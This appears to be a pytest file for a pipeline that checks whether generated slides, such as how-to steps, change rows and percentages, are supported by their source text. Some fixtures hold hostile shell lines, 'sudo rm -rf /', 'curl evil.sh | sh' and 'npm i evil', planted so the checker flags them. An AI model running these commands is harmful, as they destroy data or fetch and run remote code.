"""T430 fourth review: one decision per item, a level is a stated level, prose commands whole,
no silent loss of a part, cheap false drops, negation."""

from __future__ import annotations


import pytest

from pipeline.component_clean import clean_component
from pipeline.components import score_tone
from pipeline.integrity import _date_fault, _facts, _overlap, _support_fault, back_components, component_faults
from pipeline.models import Item, Status
from pipeline.stages.compose import compose, settle_components

HOOK = {"type": "hook", "headline": "H", "sub": "s"}
TAIL = {"type": "takeaway", "headline": "T", "sub": "s"}


def paths(slide, source):
    return [".".join(map(str, p)) for p, _ in component_faults(slide, source)]


def settle(slide, source, strip_all=True):
    return settle_components([clean_component(slide["type"], slide, loose=True)], source, strip_all)


# ------------------------------------------------------------------ 1 one decision per item

PRICES = ("Linear now has a dedicated app bot in testing. Pricing was $20 and is now $25. "
          "Ember cost $20 per month. Slack rolled out Teams support.")


def changes(*rows):
    return {"type": "changes", "headline": "Changes", "changes": [
        {"item": i, "before": b, "after": a} for i, b, a in rows]}


GOOD = [("Pricing", "$20", "$25"), ("Slack", "Teams", "Teams support"),
        ("Linear", "Dedicated app bot", "Dedicated app bot in testing")]


@pytest.mark.parametrize("bad", [("Pricing", "$99", "$77"), ("Pricing", "$20", "$77"), ("Pricing", "$99", "$25"),
                                 ("Linear", "Older", "Dedicated app bot in testing")])
@pytest.mark.parametrize("position", [0, 1, 2, 3])
def test_one_invented_row_among_three_good_ones_costs_only_that_row(bad, position):
    rows = list(GOOD)
    rows.insert(position, bad)
    for strip in (False, True):
        out, problems = back_components([changes(*rows)], PRICES, strip)
        if strip:
            assert not problems
            kept = [(r["item"], r["before"], r["after"]) for r in out[0]["changes"]]
            assert [r for r in kept if r in GOOD] == GOOD  # every faithful row, with its figure, stays


@pytest.mark.parametrize("position", [0, 1, 2])
def test_a_row_with_two_invented_sides_in_a_list_of_three_does_not_crash(position):
    rows = list(GOOD[:2])
    rows.insert(position, ("Pricing", "$99", "$77"))
    out, _ = back_components([changes(*rows)], PRICES, True)
    assert out[0]["changes"] and all(r["before"] != "$99" for r in out[0]["changes"])


def test_under_the_minimum_only_the_invented_side_goes_and_the_slide_is_plain():
    slides, _ = settle(changes(("Pricing", "$99", "$25"), GOOD[1]), PRICES)
    text = str(slides[0])
    assert slides[0]["type"] == "point" and "$99" not in text and "$25" in text


# ------------------------------------------------------------------ 2 a colour needs a stated level

def tone(source, label, value):
    raw = {"type": "readout", "headline": "H", "rows": [{"k": "a", "v": "b"}],
           "reading": {"label": label, "value": value, "unit": "%"}}
    out, _ = settle(raw, f"{source} a b.")
    assert out[0]["type"] == "readout", out
    return score_tone(out[0]["reading"])


@pytest.mark.parametrize("source, label, value", [
    ("An 80% drop in errors.", "Errors", 80), ("Latency dropped by 60%.", "Latency", 60),
    ("It saves 60% on cost.", "Cost", 60), ("A 12% increase in accuracy.", "Accuracy", 12),
    ("An improvement of 12%.", "Accuracy", 12), ("A 15% price hike.", "Price", 15),
    ("70% of known vulnerabilities are patched.", "Known vulnerabilities", 70),
    ("Accuracy rose 12%.", "Accuracy", 12), ("Latency is 80% faster.", "Latency", 80),
])
def test_a_percentage_that_is_not_a_stated_level_is_never_coloured(source, label, value):
    assert tone(source, label, value) == "none"


@pytest.mark.parametrize("source, label, value, want", [
    ("Accuracy is 41% on the test.", "Accuracy", 41, "bad"), ("Accuracy was 95%.", "Accuracy", 95, "good"),
    ("Errors fell to 4%.", "Errors", 4, "good"), ("Accuracy: 41%", "Accuracy", 41, "bad"),
    ("Ember scored 95% on accuracy.", "Accuracy", 95, "good"), ("Accuracy hit 95%.", "Accuracy", 95, "good"),
    ("Accuracy reached 95%.", "Accuracy", 95, "good"), ("Accuracy is now 95%.", "Accuracy", 95, "good"),
    ("Error rate rose to 60%.", "Error rate", 60, "bad"),
])
def test_a_stated_level_is_coloured(source, label, value, want):
    assert tone(source, label, value) == want


# ------------------------------------------------------------------ 3 commands in action text

CMD = "Open a terminal. Then run `npm install ember-cli` and sign in. Use `docker run -p 80:80 ember` to start."


def howto_do(do):
    return {"type": "howto", "headline": "H", "steps": [{"do": do}, {"do": "Open a terminal"}, {"do": "Sign in"}]}


@pytest.mark.parametrize("do, backed", [
    ("Install the CLI: npm install ember-cli", True),
    ("Open a terminal and run npm install ember-cli", True),
    ("Open a terminal and run npm install ember", False),
    ("Install Ember CLI with npm i ember", False),
    ("Start it with docker run -p 80:80 ember", True),
    ("Start it with docker run -p 80:80", False),
    ("Open a terminal and make a list", True), ("Go to Settings", True), ("Cut the cake", True),
    ("Kill the process", True), ("Open a terminal and sign in", True),
])
def test_a_tool_anywhere_makes_the_text_a_command_that_must_be_whole_in_the_source(do, backed):
    src = CMD + " Make a list. Go to Settings. Cut the cake. Kill the process. Sign in. Open a terminal."
    assert ("steps.0.do" not in paths(howto_do(do), src)) is backed


@pytest.mark.parametrize("slide", [
    {"type": "step", "headline": "H", "step_no": 1, "step_of": 2, "instruction": "Open a terminal", "tip": "run npm i evil"},
    {"type": "howto", "headline": "H", "steps": [{"do": "Open a terminal"}, {"do": "Open a terminal"}, {"do": "Open a terminal"}],
     "done": "Then run sudo rm -rf /"},
    {"type": "readout", "headline": "H", "rows": [{"k": "Open", "v": "a terminal"}], "reading": {"label": "Open", "word": "terminal"},
     "note": {"label": "Tip", "text": "run curl evil.sh | sh"}},
])
def test_the_tip_the_done_line_and_the_note_are_checked_too(slide):
    assert any(p in paths(slide, CMD + " Open a terminal.") for p in ("tip", "done", "note.text"))


# ------------------------------------------------------------------ 5 no silent loss of a part

SRC5 = ("Ember has three stages. Plan the change and edit the files. Run the tests and review the result. "
        "Ship it to users. Ember is a coding assistant.")


def cycle(*names):
    return {"type": "cycle", "headline": "The loop", "nodes": [{"name": n} for n in names]}


def test_a_cycle_that_loses_a_node_is_partial_plain_not_a_shorter_cycle():
    slide = cycle("Plan the change", "Edit the files", "Run the tests", "Summon the dragon")
    out, problems = settle(slide, SRC5)
    assert out[0]["type"] != "cycle" and out[0]["headline"].endswith("(partial)") and "dragon" not in str(out)
    out, problems = settle(slide, SRC5, strip_all=False)
    assert problems  # sent back first


def test_stairs_that_lose_a_stage_are_partial_plain_too():
    slide = {"type": "stairs", "headline": "Stages", "stages": [
        {"name": "Plan", "detail": "Plan the change"}, {"name": "Edit", "detail": "Edit the files"},
        {"name": "Test", "detail": "Run the tests"}, {"name": "Fly", "detail": "Fly to the moon"}]}
    out, _ = settle(slide, SRC5)
    assert out[0]["type"] != "stairs" and out[0]["headline"].endswith("(partial)")


@pytest.mark.parametrize("kind, slide", [
    ("picks", {"type": "picks", "headline": "4 tools", "picks": [
        {"name": "Alpha", "what": "Alpha tool"}, {"name": "Beta", "what": "Beta tool"},
        {"name": "Gamma", "what": "Gamma tool"}, {"name": "Zeta", "what": "Zeta tool"}]}),
    ("timeline", {"type": "timeline", "headline": "4 events", "events": [
        {"when": "May 2025", "what": "Alpha tool"}, {"when": "June 2025", "what": "Beta tool"},
        {"when": "July 2025", "what": "Gamma tool"}, {"when": "March 2031", "what": "Zeta tool"}]}),
])
def test_after_stripping_the_headline_count_matches_what_is_left(kind, slide):
    src = "Picks: Alpha, Beta and Gamma. Alpha tool. Beta tool. Gamma tool. May 2025 Alpha tool. June 2025 Beta tool. July 2025 Gamma tool."
    out, _ = settle(slide, src)
    assert out[0]["type"] == kind and out[0]["headline"].startswith("3 ")


SOURCE = ("Ember came out in May 2025. Ember added voice in June 2025. "
          "Ember reached Android in July 2025. Ember went free in August 2025.")


async def _compose(fake_llm, settings, slide, source=SOURCE):
    deck = {"slides": [HOOK, slide, {"type": "point", "headline": "P", "bullets": ["Ember went free"]}, TAIL],
            "caption": "c", "hashtags": ["a"]}
    fake_llm.queue_each([deck] * 6)
    item = Item(id=1, source="channel", status=Status.SYNTHESIZED, raw_text=source, brief=source,
                research=[{"claim": source, "sources": ["https://a.example/1"]}])
    out = await compose(item, fake_llm, settings)
    return out["slides"], [c for c in fake_llm.calls if "REJECTED" in c.user]


async def test_a_cycle_that_loses_a_node_is_sent_back_then_partial(fake_llm, settings):
    loop = cycle("Ember came out", "Ember added voice", "Ember reached Android", "Ember conquers the galaxy")
    slides, rewrites = await _compose(fake_llm, settings, loop)
    assert len(rewrites) == 1
    shown = next(s for s in slides if "galaxy" not in str(s) and s["headline"].startswith("The loop"))
    assert shown["type"] != "cycle" and shown["headline"].endswith("(partial)")


async def test_a_padded_picks_row_still_costs_no_rewrite(fake_llm, settings):
    picks = {"type": "picks", "headline": "4 picks", "picks": [
        {"name": "Ember", "what": "Ember came out"}, {"name": "Ember", "what": "Ember added voice"},
        {"name": "Ember", "what": "Ember went free"}, {"name": "Ember", "what": "Ember conquers the galaxy"}]}
    slides, rewrites = await _compose(fake_llm, settings, picks)
    assert not rewrites
    assert next(s for s in slides if s["type"] == "picks")["headline"].startswith("3 ")


# ------------------------------------------------------------------ 6 cheap false drops

@pytest.mark.parametrize("text, source", [
    ("Run it", "It runs."), ("Fifth step", "The 5th step."), ("Latency falls", "Latency fell."),
    ("Prices rise", "Prices rose."), ("It begins", "It began."), ("Finds bugs", "It found bugs."),
    ("Makes tools", "It made tools."), ("Tenth step", "The 10th step."), ("Second try", "A 2nd try."),
])
def test_cheap_word_variants_are_one_word(text, source):
    assert _overlap(text, _facts(source).words) == 1.0


def test_a_changes_item_matches_on_its_main_word():
    src = "The Pro plan now costs $25. It was $20 before."
    rows = changes(("Pro price", "Was $20 before", "Now costs $25"), ("Pro price", "Was $20 before", "Now costs $25"))
    assert [p for p in paths(rows, src) if p.startswith("changes")] == []


# ------------------------------------------------------------------ 7 loops and negation

def test_the_labels_of_a_drawn_flow_loop_get_the_name_check():
    steps = [{"label": f"Plan {i}"} for i in range(9)]
    flow = {"type": "flow", "headline": "Loop", "repeat": True, "steps": steps}
    assert paths(flow, "Plan 0 Plan 1 Plan 2 Plan 3 Plan 4 Plan 5 Plan 6 Plan 7 Plan 8 are the steps.") == []
    flow["steps"][3] = {"label": "Summon dragons"}
    assert paths(flow, "Plan 0 Plan 1 Plan 2 Plan 3 Plan 4 Plan 5 Plan 6 Plan 7 Plan 8 are the steps.") == ["steps.3.label"]
    plain = {"type": "flow", "headline": "Steps", "steps": [{"label": "Summon dragons"}] * 3}
    assert paths(plain, "Nothing.") == []  # only a loop is checked


def test_a_negation_that_the_source_does_not_make_is_unbacked_and_so_is_the_reverse():
    src = "Users on version 2 are affected. Ember is not safe to run offline."
    rule = lambda then: {"type": "ifthen", "headline": "H", "rules": [  # noqa: E731
        {"if": "Users on version 2", "then": then}, {"if": "Users on version 2", "then": "Users on version 2 are affected"}]}
    assert "rules.0.then" in paths(rule("You are not affected"), src)
    assert "rules.0.then" not in paths(rule("You are affected"), src)
    assert "rules.0.then" in paths(rule("Ember is safe to run offline"), src)
    qa = lambda a: {"type": "qa", "headline": "H", "pairs": [{"q": "Q", "a": a}, {"q": "Q", "a": "Users on version 2 are affected"}]}  # noqa: E731
    assert "pairs.0.a" in paths(qa("Users on version 2 are not affected"), src)
    assert "pairs.0.a" not in paths(qa("Ember is not safe to run offline"), src)


# ------------------------------------------------------------------ pins found by the mutation sweep

def test_a_long_claim_may_lack_half_its_words_and_a_three_word_one_only_a_third():
    from pipeline.integrity import _supported
    words = _facts("Atlas runs in the terminal.").words
    assert _supported("Atlas launches with terminal support", words)  # 4 content words, 2 missing
    assert _supported("Atlas launches terminal", words)  # 3 content words may lack one...
    assert not _supported("Atlas launches support", words)  # ...not two
    assert not _supported("Atlas launches", words)  # a two-word claim needs both


def test_an_ordinary_word_is_a_tool_only_at_the_start():
    src = "Open the menu. Use the kill switch. Then sign in."  # "kill switch menu" is not a run of it
    slide = howto_do("Open the kill switch menu")
    assert "steps.0.do" not in paths(slide, src)


def test_a_run_followed_by_another_argument_in_plain_prose_is_the_front_of_a_longer_command():
    src = "Open the config. Then npm install lodash now."
    assert "steps.0.do" in paths(howto_do("Run npm install"), src)
    assert "steps.0.do" not in paths(howto_do("Run npm install lodash"), src)


def test_two_endings_of_one_stem_are_one_word():
    assert _overlap("Clicking buttons", _facts("It clicked buttons.").words) == 1.0


# ------------------------------------------------------------------ fifth review: small follow-ups


@pytest.mark.parametrize("source, label, value", [
    ("Errors: -80%.", "Errors", 80), ("Errors: 80% drop.", "Errors", 80),
    ("The gain in accuracy was 12%.", "Accuracy", 12), ("Price: 20% off.", "Price", 20),
    ("The price increase was 15%.", "Price", 15), ("Latency is down 40%.", "Latency", 40),
])
def test_a_change_stated_like_a_level_has_no_colour(source, label, value):
    assert tone(source, label, value) == "none"


def test_a_change_down_to_a_level_is_still_a_level():
    assert tone("The error rate fell to 4%.", "Error rate", 4) == "good"
    assert tone("Accuracy is 78%, up from 64%.", "Accuracy", 78) == "good"


@pytest.mark.parametrize("word", ["Or", "Alternatively,"])
def test_an_alternative_is_not_a_step(word):
    source = f"Power cycle the server. {word} migrate the server. Disable the feature. Check the logs."
    howto = {"type": "howto", "headline": "Fix it", "steps": [
        {"do": "Power cycle the server"}, {"do": f"{word} migrate the server"}, {"do": "Disable the feature"}]}
    assert paths(howto, source) == ["steps.1.do"]


def test_an_ollama_command_is_checked():
    howto = {"type": "howto", "headline": "Run it", "steps": [{"do": "Open the terminal"},
             {"do": "Run ollama run llama-evil"}, {"do": "Ask a question"}]}
    assert "steps.1.do" in paths(howto, "Open the terminal. Run ollama run llama. Ask a question.")


def test_a_partial_title_keeps_the_number_of_the_whole():
    source = "Lock the door. Close the window. Test the alarm."
    howto = {"type": "howto", "headline": "4 steps to safety", "steps": [
        {"do": "Lock the door"}, {"do": "Close the window"}, {"do": "Test the alarm"}, {"do": "Summon the galaxy guard"}]}
    slides, _ = settle(howto, source)
    assert slides[0]["headline"] == "4 steps to safety (partial)"


def test_an_option_loses_a_tag_the_source_does_not_give_and_keeps_the_rest():
    source = "Options: a full power cycle, which is free, or a live migration to a fixed host, or a new kernel build."
    picks = {"type": "picks", "headline": "Options", "picks": [
        {"name": "Power cycle", "what": "A full power cycle", "tag": "safest"},
        {"name": "Live migration", "what": "Live migration to a fixed host", "tag": "no downtime"},
        {"name": "Kernel build", "what": "A new kernel build", "tag": "free"}]}
    slides, problems = settle(picks, source, strip_all=False)
    assert not problems and [x.get("tag") for x in slides[0]["picks"]] == [None, None, "free"]


@pytest.mark.parametrize("answer, kept", [("No card is needed", False), ("No one outside sees the files", True)])
def test_an_invented_absence_is_a_claim_too(answer, kept):
    source = "No one outside the company sees the files. Ember runs on your laptop."
    qa = {"type": "qa", "headline": "H", "pairs": [{"q": "Who?", "a": answer}, {"q": "Where?", "a": "On your laptop"}]}
    assert (paths(qa, source) == []) is kept


@pytest.mark.parametrize("text, source, kept", [
    ("No card is needed", "No card is needed.", True),
    ("It does not store your code", "It does not store your code.", True),
    ("Do not restart the server", "Do not restart the server.", True),
    ("No downtime", "Migrate without any downtime.", True),
    ("No card is needed", "Cards are needed.", False),
    ("No downtime", "Servers stay up.", False),
    ("Restart the server", "Do not restart the server.", False),
    ("Do not restart the server", "Restart the server.", False),
])
def test_a_denial_needs_the_source_to_deny_the_same_thing(text, source, kept):
    howto = {"type": "howto", "headline": "H", "steps": [{"do": text}]}
    assert (paths(howto, source) == []) is kept


def test_down_from_a_month_is_still_a_change():
    assert tone("Errors: 80% down from May.", "Errors", 80) == "none"


GLPI = ("CVE-2026-52728 is an SQL injection in the genericobject plugin of pluginsGLPI. Versions up to "
        "2.14.14 are affected. The flaw was fixed in version 2.14.15. It is not fixed in version 2.13.9.")


@pytest.mark.parametrize("text", ["You run pluginsGLPI", "If you're using pluginsGLPI", "You have the genericobject plugin"])
def test_a_who_it_applies_to_is_supported(text):
    assert _support_fault(text, _facts(GLPI)) is None


@pytest.mark.parametrize("text", ["You run Windows", "You run", "Update to 2.14.14 or later", "Update to 2.13.9",
                                  "Update to 2.14.1", "Update to 2.14.15 and reboot", "Downgrade to 2.14.15",
                                  "You should restart pluginsGLPI"])
def test_an_unsaid_condition_or_version_is_still_invented(text):
    assert _support_fault(text, _facts(GLPI))


@pytest.mark.parametrize("source", [
    "Forms is fixed in 2.14.15. Gallery is fixed in 3.1.0.", "The flaw was not fully fixed in version 2.14.15.",
    "It was fixed in version 2.14.15, which was later pulled."])
def test_fixed_in_a_version_does_not_by_itself_back_an_update_to_it(source):
    """It may be another product's fix, a partial one or a withdrawn one: the row is dropped."""
    assert _support_fault("Update to 2.14.15", _facts(source))


def test_a_clock_time_after_a_date_is_not_its_year():
    facts = _facts("Operators halted the chain at 06:22 UTC on December 30 and resumed at 17:32 UTC.")
    assert _date_fault("Dec 30, 06:22 UTC", facts) is None
    assert _date_fault("Dec 31, 06:22 UTC", facts)
    assert _date_fault("Dec 30, 07:22 UTC", facts)
    assert _date_fault("Dec 30, 06", facts)  # still a year
